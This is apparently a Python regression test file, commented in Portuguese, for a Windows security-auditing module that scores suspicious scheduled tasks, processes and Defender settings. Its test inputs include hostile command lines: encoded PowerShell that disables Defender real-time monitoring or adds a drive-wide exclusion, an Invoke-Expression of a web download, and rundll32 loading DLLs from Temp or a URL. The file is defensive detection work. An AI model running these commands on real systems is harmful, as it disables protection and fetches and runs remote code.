"""Regressões de precisão: nenhuma amostra é executada e não há mutações reais."""
import base64
from unittest.mock import patch
import protecao as p

PS = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
SEARCH = r"C:\Windows\System32\SearchProtocolHost.exe"
RUNDLL = r"C:\Windows\System32\rundll32.exe"

def enc(texto):
    return "-NoProfile -NonInteractive -EncodedCommand "+base64.b64encode(texto.encode("utf-16-le")).decode()

def tarefa(exe,args,pasta="\\Microsoft\\Windows\\ApplicationData\\"):
    return {"nome":"CleanupTemporaryState","pasta":pasta,"estado":"Ready","acoes":[
        {"exe":exe,"args":args,"cwd":"","classe":"MSFT_TaskExecAction"}]}

def testar():
    # Não é allowlist: nome do Windows nunca neutraliza um caminho/argumento suspeito.
    for exe,args in [
        (SEARCH,r"C:\Users\Ana\AppData\Local\Temp\WindowsSearch"),
        (PS,enc("Get-Date")),
        (PS,enc("Get-Date").replace("-NonInteractive ","")),
        (PS,enc("Get-MpPreference")),
        (RUNDLL,r"Windows.Storage.ApplicationData.dll,CleanupTemporaryState %LOCALAPPDATA%\Temp"),
        (r"C:\Program Files\Tool\app.exe",r"--cache C:\Temp\debug_tool"),
    ]:
        sinais=p._suspeita(exe,args)
        assert sinais and p._risco(sinais)=="Revisão",(exe,args,sinais)
    assert not p._suspeita(r"C:\Program Files\debug_toolkit\normal.exe","")
    assert not p._suspeita(SEARCH,"")
    for exe,args in [
        (r"C:\Users\Ana\AppData\Local\Temp\SearchProtocolHost.exe",""),
        (r"C:\ProgramData\GuardJava_net5\PiloMeta.exe",""),
        (r"C:\ProgramData\MSVS_x86\x.exe",""),
        (PS,enc("Set-MpPreference -DisableRealtimeMonitoring $true")),
        (PS,enc("Add-MpPreference -ExclusionPath 'C:\\'")),
        (PS,"-EncodedCommand !"),
        (PS,"-EncodedCommand"),
        (PS,enc("Get-Date")+"!"),
        ("cmd.exe","/c powershell.exe "+enc("Set-MpPreference -DisableRealtimeMonitoring $true")),
        (PS,"-EncodedCommand "+"A"*65540),
        (PS,r"-WindowStyle Hidden -Command C:\Users\Ana\AppData\Local\Temp\a.ps1"),
        (PS,"-Command 'Invoke-Expression (Invoke-WebRequest https://example.invalid)'"),
        (RUNDLL,r"C:\Users\Ana\AppData\Local\Temp\a.dll,Entry"),
        (RUNDLL,"https://example.invalid/a.dll"),
    ]:
        sinais=p._suspeita(exe,args)
        assert sinais and p._risco(sinais)=="Atenção",(exe,sinais)
    # Mesmo pasta Microsoft não oculta ameaça, e não autoriza mutação automática.
    a,_=p._tarefa_achado(tarefa(RUNDLL,r"%LOCALAPPDATA%\Temp"))
    assert a.risco=="Revisão" and not a.acao
    a,_=p._tarefa_achado(tarefa(PS,enc("Set-MpPreference -DisableRealtimeMonitoring $true")))
    assert a.risco=="Atenção" and not a.acao
    a,_=p._tarefa_achado(tarefa(RUNDLL,r"%LOCALAPPDATA%\Temp","\\"))
    assert a.risco=="Revisão" and not a.acao
    with patch.object(p,"_json") as json_call:
        try:p.corrigir_tarefa(a)
        except ValueError:pass
        else:raise AssertionError("Correção de indício fraco permitida")
        json_call.assert_not_called()
    a,_=p._tarefa_achado(tarefa(r"C:\Temp\teste.exe","","\\"))
    assert a.risco=="Atenção" and a.acao=="tarefa"
    # O coletor exclui somente o próprio processo por PID (não todo PowerShell).
    assert "Where-Object {$_.ProcessId -ne $PID}" in p.PERSISTENCIA_PS
    r={"status":{"AntivirusEnabled":False},"pref":{"path":["D:\\"],"process":[],"ext":[]},"erros":[]}
    assert all(x.risco=="Alto" for x in p.achados_estado(r))
    proc={"Name":"powershell.exe","ExecutablePath":PS,"CommandLine":enc("Get-Date"),
          "ProcessId":123,"Criacao":"2026-01-01T12:00:00.0000000Z"}
    dados={"tarefas":[tarefa(RUNDLL,r"%LOCALAPPDATA%\Temp")],
           "processos":[proc,dict(proc,ProcessId=124,CommandLine=enc("Set-MpPreference -DisableRealtimeMonitoring $true"))],
           "wmi":[{"Name":"Revisão WMI","CommandLineTemplate":"exemplo"}],
           "ameacas":[{"IsActive":True,"ThreatID":123,"ThreatName":"Amostra simulada"}],"erros":[]}
    confirmado=p.Achado("arquivo",r"C:\ProgramData\x.dll","Confirmado","Hash conhecido","Amostra simulada")
    with patch.object(p,"estado",return_value=r),patch.object(p,"persistencia",return_value=dados),patch.object(p,"_filhos",return_value=[]),patch.object(p,"_auditar_hashes",return_value=([confirmado],1,True)) as hashes:
        achados,erros,n,_=p.auditar()
        assert n==1 and erros and confirmado in achados
        assert any(x.tipo=="ameaca" and x.risco=="Alto" for x in achados)
        assert any(x.tipo=="wmi" and x.risco=="Atenção" for x in achados)
        processos=[x for x in achados if x.tipo=="processos"]
        assert len(processos)==2 and {x.risco for x in processos}=={"Revisão","Atenção"}
        assert len({x.chave for x in processos})==2
        assert PS in hashes.call_args.args[0]
        assert any(x.tipo=="tarefa" and x.risco=="Revisão" for x in achados)
        with patch.object(p,"_json",return_value={"ativo":True}) as revalidar:
            assert "ainda presente" in p.verificar(processos[0])
            assert "CreationDate" in revalidar.call_args.args[0] and "ProcessId" in revalidar.call_args.args[0]
    from types import SimpleNamespace
    sha=next(iter(p.IOC))
    with patch.object(p,"_regular",return_value=SimpleNamespace(st_size=1)),patch.object(p,"_hash",return_value=sha),patch.object(p,"_subpasta",return_value=True):
        found,n,partial=p._auditar_hashes([r"C:\ProgramData\amostra.dll"])
        assert n==1 and not partial and found[0].risco=="Confirmado" and found[0].acao=="arquivo"
    print("Proteção: sinais isolados, sinais fortes, identidade, correções e IOC aprovados.",flush=True)

if __name__=="__main__":
    testar()
